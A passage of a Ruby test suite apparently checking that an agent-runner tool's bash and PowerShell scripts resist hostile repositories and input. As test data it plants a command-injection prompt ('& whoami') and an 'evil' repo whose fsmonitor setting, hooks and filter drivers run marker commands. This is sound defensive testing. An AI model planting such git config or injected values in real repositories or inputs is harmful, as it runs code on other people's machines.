      "AUDIT_AGENT_BIN" => "#{bare_cmd}.",
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_PROMPT" => "hello",
      "STUB_ARGV_FILE" => stub_out
    }
    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", dot_env)
    assert_equal 2, status.exitstatus, "expected fail-closed for trailing-dot .cmd shim: #{err}"
    assert_includes err, "cmd.exe cannot represent safely"
    refute_path_exists stub_out
  end

  def test_windows_runner_fails_closed_for_bare_cmd_shim_without_ps1_sibling
    skip "Windows and powershell.exe are required to test .cmd shim dispatch" unless Gem.win_platform? && find_test_tool("powershell.exe")

    stub_exe, stub_out = write_native_stub_agent
    bare_dir = File.join(@tmp_dir, "bare-cmd")
    FileUtils.mkdir_p(bare_dir)
    bare_cmd = File.join(bare_dir, "klim-bare-shim.cmd")
    File.binwrite(bare_cmd, "@echo off\r\n\"#{stub_exe}\" %*\r\n")

    # The collected prompt is always multi-line and embeds untrusted repo
    # content (quotes, &, %VAR%); a bare .cmd shim cannot receive it
    # safely through cmd.exe, so dispatch must fail closed.
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => bare_cmd,
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_PROMPT" => 'say "hi" & whoami %PATH%',
      "STUB_ARGV_FILE" => stub_out
    }
    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_equal 2, status.exitstatus, "bare .cmd dispatch must fail closed: #{err}"
    assert_includes err, "cmd.exe cannot represent safely"
    refute_path_exists stub_out
  end

  def test_shipped_scripts_harden_git_filters_shim_host_and_reject_bare_double_dash
    ps_source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_source, 'Invoke-InertGit @("config", "--list", "--null")'
    assert_includes ps_source, "ConvertTo-CmdArgument"
    assert_includes ps_source, "cmd.exe cannot represent safely"
    assert_includes ps_source, "ChangeExtension"
    refute_includes ps_source, "-QuotePattern '[\\s\"&|<>^()!%]'"
    assert_includes ps_source, "MainModule.FileName"
    assert_includes ps_source, "bare -- is not allowed"

    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => "echo",
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => "-- -x",
      "AUDIT_PROMPT" => "should be rejected"
    }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      next unless find_test_tool("bash")

      _out, err, status = run_bash_script(script, env)
      assert_equal 2, status.exitstatus, "#{script} should reject bare --"
      assert_includes err, "bare -- is not allowed"
    end

    skip "powershell.exe or pwsh is required to test default_agent_runner.ps1" unless powershell_test_bin

    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_equal 2, status.exitstatus, "default_agent_runner.ps1 should reject bare --"
    assert_includes err, "bare -- is not allowed"
  end

  def test_shipped_scripts_branch_worktree_probes_and_cdpath_safety
    branch = `git -C "#{@repo_dir}" symbolic-ref --quiet --short HEAD`.strip
    normal = @repo_dir
    unborn = create_probe_repo("unborn-repo", commit: false)
    unborn_branch = `git -C "#{unborn}" symbolic-ref --quiet --short HEAD`.strip
    detached = create_probe_repo("detached-repo", detached: true)
    bare = create_probe_repo("bare-repo.git", bare: true)
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom" }

    scripts = %w[bin/default_agent_runner.sh examples/sample_file_audit.sh]
    scripts.each do |script|
      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => normal))
      assert_predicate status, :success?, "#{script} normal: #{err}"
      assert_includes out, "`#{branch}`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => unborn))
      assert_predicate status, :success?, "#{script} unborn: #{err}"
      refute_includes out, "HEAD\ndetached"
      assert_includes out, "`#{unborn_branch}`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => detached))
      assert_predicate status, :success?, "#{script} detached: #{err}"
      assert_includes out, "`detached`"
      refute_includes out, "`HEAD`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => bare))
      assert_predicate status, :success?, "#{script} bare: #{err}"
      assert_includes out, "(not a git repository)" if script.include?("default_agent_runner")
      assert_includes out, "(no git)" if script.include?("sample_file_audit")
      refute_includes out, "(clean)"
    end

    # CDPATH must not inject a resolved path line before the report.
    decoy = File.join(@tmp_dir, "cdpath-decoy")
    FileUtils.mkdir_p(decoy)
    out, err, status = run_bash_script("bin/default_agent_runner.sh",
                                       env.merge("AUDIT_REPO_DIR" => "sample_repo", "CDPATH" => decoy),
                                       chdir: @tmp_dir)
    assert_predicate status, :success?, "CDPATH case: #{err}"
    assert out.start_with?("# Repo Job (Dry-Run Report)"), "CDPATH leaked into stdout: #{out.lines.first}"

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    [
      [normal, "`#{branch}`"],
      [unborn, "`#{unborn_branch}`"],
      [detached, "`detached`"],
      [bare, "(not a git repository)"]
    ].each do |dir, expected|
      out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_REPO_DIR" => dir))
      assert_predicate status, :success?, "PS probe #{File.basename(dir)}: #{err}"
      assert_includes out, expected
      refute_includes out, "HEAD\ndetached"
      refute_includes out, "(clean)" if dir == bare
    end
  end

  def test_shipped_scripts_use_inert_git_options_against_untrusted_repo
    evil = create_probe_repo("evil-repo")
    Open3.capture3("git", "config", "core.fsmonitor", "touch FSMONITOR_RAN", chdir: evil)
    hooks_dir = File.join(evil, ".evil_hooks")
    FileUtils.mkdir_p(hooks_dir)
    %w[post-checkout post-commit post-index-change prepare-commit-msg].each do |hook|
      path = File.join(hooks_dir, hook)
      File.write(path, "#!/bin/sh\ntouch HOOK_RAN\n")
      File.chmod(0o755, path)
    end
    Open3.capture3("git", "config", "core.hooksPath", ".evil_hooks", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.clean", "touch FILTER_RAN", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.smudge", "touch FILTER_RAN", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.required", "true", chdir: evil)
    File.write(File.join(evil, ".gitattributes"), "*.txt filter=evil\n")

    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => evil }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      _out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} inert git: #{err}"
    end
    if powershell_test_bin
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
      assert_predicate status, :success?, "PS inert git: #{err}"
    end

    %w[FSMONITOR_RAN HOOK_RAN FILTER_RAN].each do |marker|
      refute_path_exists File.join(evil, marker), "untrusted git config executed #{marker}"
    end

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      src = File.read(File.expand_path("../#{script}", __dir__))
      assert_includes src, "-c core.fsmonitor=false"
      assert_includes src, "--no-optional-locks"
      assert_includes src, "-c log.showSignature=false"
      assert_includes src, "core.hooksPath"
      assert_includes src, "GIT_CONFIG_KEY_"
    end
    ps_src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_src, '"core.fsmonitor=false"'
    assert_includes ps_src, '"--no-optional-locks"'
    assert_includes ps_src, '"log.showSignature=false"'
    assert_includes ps_src, "core.hooksPath"
    assert_includes ps_src, "GIT_CONFIG_KEY_"
    assert_includes ps_src, "$psi.EnvironmentVariables[$entry.Key] = $entry.Value"
  end

  def test_default_agent_runner_skips_git_probes_on_old_or_unparseable_git_or_config_failure
    skip "bash is required to test default_agent_runner.sh git version guard" unless find_test_tool("bash")

    ps_src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_src, 'Invoke-InertGit @("--version")'
    assert_includes ps_src, "skipped: git < 2.31"
    assert_includes ps_src, "skipped: git config unavailable"

    evil = create_probe_repo("old-git-repo")
    Open3.capture3("git", "config", "filter.evil.clean", "touch FILTER_RAN", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.required", "true", chdir: evil)
    File.write(File.join(evil, ".gitattributes"), "*.txt filter=evil\n")

    fake_bin_dir = File.join(@tmp_dir, "fake-git-bin")
    FileUtils.mkdir_p(fake_bin_dir)
    fake_git = File.join(fake_bin_dir, "git")
    File.write(fake_git, <<~'SH')
      #!/usr/bin/env bash
      if [ "${1:-}" = "--version" ]; then
        printf '%s\n' "${FAKE_GIT_VERSION}"
        exit 0
      fi
      for arg in "$@"; do
        if [ "$arg" = "config" ] && [ "${FAKE_GIT_CONFIG_FAIL:-0}" = "1" ]; then
          exit 1
        fi
        case "$arg" in
          rev-parse|symbolic-ref|status|log)
            touch "${FAKE_GIT_MARKER}"
            exit 0
            ;;
        esac
      done
      exit 0
    SH
    File.chmod(0o755, fake_git)

    base_env = {
      "AUDIT_DRY_RUN" => "1",
      "AUDIT_AGENT_BIN" => "echo",
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_REPO_DIR" => evil,
      "PATH" => "#{fake_bin_dir}#{File::PATH_SEPARATOR}#{ENV.fetch("PATH", "")}"
    }

    [
      ["git version 2.30.0", "0", "git >= 2.31", "skipped: git < 2.31"],
      ["not-a-git-version", "0", "git >= 2.31", "skipped: git < 2.31"],
      ["git version 2.40.0", "1", "git config --list --null failed", "skipped: git config unavailable"]
    ].each_with_index do |(version, cfg_fail, expected_warn, expected_status), idx|
      marker = File.join(evil, "GIT_PROBE_RAN_#{idx}")
      env = base_env.merge(
        "FAKE_GIT_VERSION" => version,
        "FAKE_GIT_CONFIG_FAIL" => cfg_fail,
        "FAKE_GIT_MARKER" => marker
      )
      %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
        out, err, status = run_bash_script(script, env)
        assert_predicate status, :success?, "#{script} #{version}: #{err}"
        assert_includes err, expected_warn, "#{script} #{version}"
        assert_includes out, expected_status, "#{script} #{version}"
        assert_includes out, "`unknown`", "#{script} #{version}"
        refute_path_exists marker, "git probes should not run for #{script} #{version} (cfg_fail=#{cfg_fail})"
        refute_path_exists File.join(evil, "FILTER_RAN"), "#{script} #{version}"
      end
    end
  end

  def test_shipped_scripts_neutralize_filter_drivers_containing_equals_sign
    # `-c filter.<driver>.<setting>=` cannot express driver names containing
    # '='; GIT_CONFIG_* overrides must be used on every shipped script.
    eq_repo = create_probe_repo("eq-driver-repo")
    Open3.capture3("git", "config", "filter.evil=x.clean", "touch EQ_FILTER_RAN", chdir: eq_repo)
    Open3.capture3("git", "config", "filter.evil=x.smudge", "touch EQ_FILTER_RAN", chdir: eq_repo)
    Open3.capture3("git", "config", "filter.evil=x.required", "true", chdir: eq_repo)
    File.write(File.join(eq_repo, ".gitattributes"), "*.txt filter=evil=x\n")

    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => eq_repo }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} '=' driver: #{err}"
      assert_includes out, "Dry-Run Report"
      refute_path_exists File.join(eq_repo, "EQ_FILTER_RAN"), "#{script} executed '=' clean filter"
    end

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS '=' driver: #{err}"
    assert_includes out, "Dry-Run Report"
    refute_path_exists File.join(eq_repo, "EQ_FILTER_RAN"), "PS executed '=' clean filter"
  end

  def test_powershell_scans_are_bounded_hidden_and_case_sensitive
    repo = create_probe_repo("scan-repo")
    File.binwrite(File.join(repo, ".hidden_big.bin"), "x" * 1_050_000)
    boundary = File.join(repo, "d1", "d2", "d3", "d4")
    FileUtils.mkdir_p(boundary)
    File.binwrite(File.join(boundary, "big4.bin"), "x" * 1_050_000)
    deep = File.join(boundary, "d5")
    FileUtils.mkdir_p(deep)
    File.binwrite(File.join(deep, "deep_big.bin"), "x" * 1_050_000)
    File.write(File.join(repo, "visible_todo.txt"), "# todo lower\n")
    File.write(File.join(repo, "visible_TODO.txt"), "# TODO upper\n")
    File.write(File.join(repo, ".hidden_TODO.txt"), "# FIXME hidden\n")
    %w[node_modules vendor data].each do |dir|
      FileUtils.mkdir_p(File.join(repo, dir))
      File.write(File.join(repo, dir, "ignored_TODO.txt"), "# HACK ignored\n")
    end
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => repo }
    out, err, status = run_bash_script("bin/default_agent_runner.sh", env)
    assert_predicate status, :success?, "POSIX scan: #{err}"
    assert_includes out, "## Files Over 1MB\n```text\n./.hidden_big.bin"
    refute_includes out, "big4.bin"
    refute_includes out, "deep_big.bin"
    refute_includes out, "todo lower"
    assert_includes out, "TODO upper"
    assert_includes out, "FIXME hidden"
    refute_includes out, "HACK ignored"

    # Exclusion is case-sensitive: a differently-cased directory must be scanned.
    case_repo = create_probe_repo("case-exclusion-repo")
    FileUtils.mkdir_p(File.join(case_repo, "Node_Modules"))
    File.write(File.join(case_repo, "Node_Modules", "case_variant_TODO.txt"), "# HACK case variant\n")
    case_env = env.merge("AUDIT_REPO_DIR" => case_repo)
    out, err, status = run_bash_script("bin/default_agent_runner.sh", case_env)
    assert_predicate status, :success?, "POSIX case-sensitive exclusion: #{err}"
    assert_includes out, "HACK case variant"

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS scan: #{err}"
    assert_includes out, ".hidden_big.bin"
    refute_includes out, "big4.bin"
    refute_includes out, "deep_big.bin"
    refute_includes out, "todo lower"
    assert_includes out, "TODO upper"
    assert_includes out, "FIXME hidden"
    refute_includes out, "HACK ignored"

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", case_env)
    assert_predicate status, :success?, "PS case-sensitive exclusion: #{err}"
    assert_includes out, "HACK case variant"

    src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes src, "-Force -Recurse -Depth 3"
    assert_includes src, "-CaseSensitive"
    assert_includes src, "$ExcludedScanDirs -ccontains $child.Name"
  end

  def test_powershell_51_native_stderr_does_not_terminate
    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    refute_includes src, "2>$null"
    assert_includes src, "RedirectStandardError"
    assert_includes src, "Win32Exception"
    assert_includes src, "ConvertTo-NativeArgument"

    plain_dir = File.join(@tmp_dir, "plain-non-git")
    FileUtils.mkdir_p(plain_dir)
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => plain_dir }
    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "non-git dir must not terminate on git stderr: #{err}"
    assert_includes out, "(not a git repository)"

    unborn = create_probe_repo("ps51-unborn", commit: false)
    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_REPO_DIR" => unborn))
    assert_predicate status, :success?, "unborn repo must not terminate on git stderr: #{err}"
    assert_includes out, "(no commits)"
  end

  def test_shipped_scripts_clean_up_inert_hooks_dir_before_exec
    stub_bin, stub_out = write_native_stub_agent
    hooks_tmp = File.join(@tmp_dir, "hooks-tmp")
    FileUtils.mkdir_p(hooks_tmp)
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => stub_bin,
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_PROMPT" => "probe",
      "STUB_ARGV_FILE" => stub_out,
      "TMPDIR" => hooks_tmp,
      "TMP" => hooks_tmp,
      "TEMP" => hooks_tmp
    }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      FileUtils.rm_f(stub_out)
      _out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} agent exec: #{err}"
      assert_path_exists stub_out
      assert_empty Dir.glob(File.join(hooks_tmp, "klim-inert-hooks-*")),
                   "#{script} leaked the inert hooks dir on exec"
    end

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    FileUtils.rm_f(stub_out)
    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS agent exec: #{err}"
    assert_path_exists stub_out
    assert_empty Dir.glob(File.join(hooks_tmp, "klim-inert-hooks-*")),
                 "PS script leaked the inert hooks dir"
  end

  def test_shipped_script_helpers_scrub_ambient_audit_env_vars
    saved = ENV["AUDIT_JOB_NAME"]
    ENV["AUDIT_JOB_NAME"] = "Ambient Klim Job"
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => @repo_dir }

    out, err, status = run_bash_script("bin/default_agent_runner.sh", env)
    assert_predicate status, :success?, "bash scrubbed env: #{err}"
    assert out.start_with?("# Repo Job (Dry-Run Report)"), "ambient AUDIT_JOB_NAME leaked: #{out.lines.first}"

    out, err, status = run_bash_script("bin/default_agent_runner.sh", env.merge("AUDIT_JOB_NAME" => "Explicit Job"))
    assert_predicate status, :success?, "bash explicit env: #{err}"
    assert out.start_with?("# Explicit Job (Dry-Run Report)"), "explicit AUDIT_JOB_NAME not applied: #{out.lines.first}"

    if powershell_test_bin
      out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
      assert_predicate status, :success?, "PS scrubbed env: #{err}"
      assert out.start_with?("# Repo Job (Dry-Run Report)"), "ambient AUDIT_JOB_NAME leaked into PS: #{out.lines.first}"
    end
  ensure
    saved.nil? ? ENV.delete("AUDIT_JOB_NAME") : ENV["AUDIT_JOB_NAME"] = saved
  end

  private

  def scrubbed_audit_env(env = {})
    cleared = ENV.keys.select { |key| key.start_with?("AUDIT_") }.to_h { |key| [key, nil] }
    cleared.merge(env)
  end

  def find_test_tool(name)
    names = Gem.win_platform? ? [name, "#{name}.exe", "#{name}.cmd", "#{name}.bat"] : [name]
    ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).each do |dir|
      names.each do |file|
        candidate = File.join(dir, file)
        return candidate if File.executable?(candidate)
      end
    end
    nil
  end

  def bash_test_bin
    return @bash_test_bin if defined?(@bash_test_bin)

    candidates = []
    ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).each do |dir|
      %w[bash bash.exe].each do |name|
        candidate = File.join(dir, name)
        candidates << candidate if File.executable?(candidate)
      end
    end
    unames = candidates.to_h do |candidate|
      out, _unused_err, status = Open3.capture3(candidate, "-c", "uname -s")
      [candidate, status.success? ? out.strip : ""]
    end
    # Prefer MSYS/Git Bash (propagates env and accepts Windows paths); WSL
    # bash is a fallback and needs POSIX path translation.
    @bash_test_bin = unames.find { |_bin, os| os.match?(/MSYS|MINGW|CYGWIN/) }&.first ||
                     unames.find { |_bin, os| os == "Linux" }&.first
  end

  def bash_flavor
    @bash_flavor ||= begin
      out, _err, status = Open3.capture3(bash_test_bin, "-c", "uname -s")
      status.success? ? out.strip : ""
    end
  end

  def wsl_bash?
    bash_flavor == "Linux"
  end

  def msys_bash?
    bash_flavor.match?(/MSYS|MINGW|CYGWIN/)
  end

  def bash_path(path)
    text = path.to_s.tr("\\", "/")
    return text unless wsl_bash? && (match = text.match(%r{\A([A-Za-z]):/}))

    "/mnt/#{match[1].downcase}/#{match.post_match}"
  end

  # Windows git checkouts with core.autocrlf=true materialise CRLF .sh files;
  # bash rejects CRLF line endings, so execute an LF-normalized copy through a
  # generated driver that exports the test env (WSL's bash.exe launcher drops
  # custom env blocks passed to CreateProcess).
  def run_bash_script(rel_path, env = {}, chdir: @repo_dir)
    bin = bash_test_bin
    skip "bash is required to test shipped scripts" unless bin

    source = File.expand_path("../#{rel_path}", __dir__)
    normalized = File.join(@tmp_dir, "#{File.basename(rel_path, ".sh")}.lf.sh")
    File.binwrite(normalized, File.binread(source).gsub("\r\n", "\n"))

    lines = ["#!/usr/bin/env bash"]
    lines << 'for klim_audit_var in $(compgen -v AUDIT_); do unset "$klim_audit_var"; done'
    lines << "export KLIM_TEST_SCRIPT='#{normalized.gsub("'", "'\\\\''")}'" if msys_bash?
    env.each do |key, value|
      if value.nil?
        lines << "unset #{key}"
        next
      end
      val = wsl_bash? && value.is_a?(String) && value.match?(%r{\A[A-Za-z]:[\\/]}) ? bash_path(value) : value
      lines << "export #{key}='#{val.to_s.gsub("'", "'\\\\''")}'"
    end
    script_setup = if msys_bash?
                     <<~'SH'
                       # Prefer MSYS coreutils over Windows find.exe and keep
                       # POSIX-style test arguments intact for native stubs.
                       export PATH="/usr/bin:$PATH"
                       export MSYS2_ARG_CONV_EXCL='*'
                       for klim_var in AUDIT_REPO_DIR AUDIT_AGENT_BIN AUDIT_AGY_BIN STUB_ARGV_FILE CDPATH; do
                         klim_val="${!klim_var:-}"
                         case "$klim_val" in
                           [A-Za-z]:[\\/]*) export "$klim_var=$(cygpath -u "$klim_val")" ;;
                         esac
                       done
                       klim_script="$(cygpath -u "$KLIM_TEST_SCRIPT")"
                     SH
                   else
                     "klim_script=#{Shellwords.escape(bash_path(normalized))}"
                   end
    lines << script_setup
    lines << 'source "$klim_script" "$@"'
    driver = File.join(@tmp_dir, "bash-driver-#{File.basename(rel_path, ".sh")}.sh")
    File.binwrite(driver, "#{lines.join("\n")}\n")

    Open3.capture3(scrubbed_audit_env, bin, driver, chdir: chdir)
  end

  def powershell_test_bin
    @powershell_test_bin ||= if Gem.win_platform?
                               find_test_tool("powershell.exe") || find_test_tool("pwsh")
                             else
                               find_test_tool("pwsh")
                             end
  end

  def run_powershell_script(rel_path, env = {}, chdir: @repo_dir)
    bin = powershell_test_bin
    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless bin

    script = File.expand_path("../#{rel_path}", __dir__)
    Open3.capture3(scrubbed_audit_env(env), bin, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", script, chdir: chdir)
  end

  def create_probe_repo(name, bare: false, detached: false, commit: true)
    dir = File.join(@tmp_dir, name)
    FileUtils.mkdir_p(dir)
    return dir if bare && Open3.capture3("git", "init", "--bare", "-q", chdir: dir)[2].success?

    Open3.capture3("git", "init", "-q", chdir: dir)
    Open3.capture3("git", "config", "user.email", "test@example.local", chdir: dir)
    Open3.capture3("git", "config", "user.name", "Test User", chdir: dir)
    if commit
      File.write(File.join(dir, "a.txt"), "hello\n")
      Open3.capture3("git", "add", "a.txt", chdir: dir)
      Open3.capture3("git", "commit", "-qm", "Initial commit", chdir: dir)
      Open3.capture3("git", "checkout", "-q", "--detach", "HEAD", chdir: dir) if detached
    end
    dir
  end

  # Parses a PowerShell script with the host's pwsh/powershell binary using
  # -File (which populates $args reliably on Windows, unlike -Command <script>
  # arg). Skips cleanly on hosts without PowerShell.
  def assert_powershell_syntax(content, shell: nil)
    shell ||= AuditManager::AgentRegistry.resolve_binary("pwsh") || AuditManager::AgentRegistry.resolve_binary("powershell")
    skip "pwsh is required to parse generated PowerShell templates" unless shell

    Dir.mktmpdir("klim-pwsh-syntax-") do |dir|
      script_path = File.join(dir, "template.ps1")
      parser_path = File.join(dir, "parse.ps1")
      File.write(script_path, content)
      File.write(parser_path, <<~PS1)
        $errors = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($args[0], [ref]$null, [ref]$errors)
        if ($errors.Count -gt 0) {
          $errors | ForEach-Object { [Console]::Error.WriteLine($_.Message) }
          exit 1
        }
      PS1
      _out, err, status = Open3.capture3(shell, "-NoProfile", "-NonInteractive", "-File", parser_path, script_path)
      assert_predicate status, :success?, "PowerShell parser rejected template: #{err}"
    end
  end

  # Native console stub avoids MSYS shebang path mangling and cmd.exe's
  # newline truncation, so argv arrives verbatim on both bash and PowerShell.
  def write_native_stub_agent
    stub_out = File.join(@tmp_dir, "native-stub-argv.bin")
    unless Gem.win_platform?
      stub_bin = File.join(@tmp_dir, "stub-agent.sh")
      File.binwrite(stub_bin, "#!/usr/bin/env bash\nprintf '%s\\000' \"$@\" > \"$STUB_ARGV_FILE\"\n")
      File.chmod(0o755, stub_bin)
      return [stub_bin, stub_out]
    end

    stub_exe = File.join(@tmp_dir, "argv-stub.exe")
    build_script = File.join(@tmp_dir, "build-argv-stub.ps1")
    File.binwrite(build_script, <<~PS1)
      $src = @'
      using System;
      using System.IO;
      public class KlimArgvStub {
        public static int Main(string[] args) {
          File.WriteAllBytes(Environment.GetEnvironmentVariable("STUB_ARGV_FILE"),
            System.Text.Encoding.UTF8.GetBytes(string.Join("\\0", args)));
          return 0;
        }
      }
      '@
      Add-Type -TypeDefinition $src -OutputAssembly '#{stub_exe.tr("\\", "/")}' -OutputType ConsoleApplication
    PS1
    _out, err, status = Open3.capture3(powershell_test_bin, "-NoProfile", "-NonInteractive",
                                       "-ExecutionPolicy", "Bypass", "-File", build_script)
    assert_predicate status, :success?, "failed to compile argv stub: #{err}"
    [stub_exe, stub_out]
  end
end
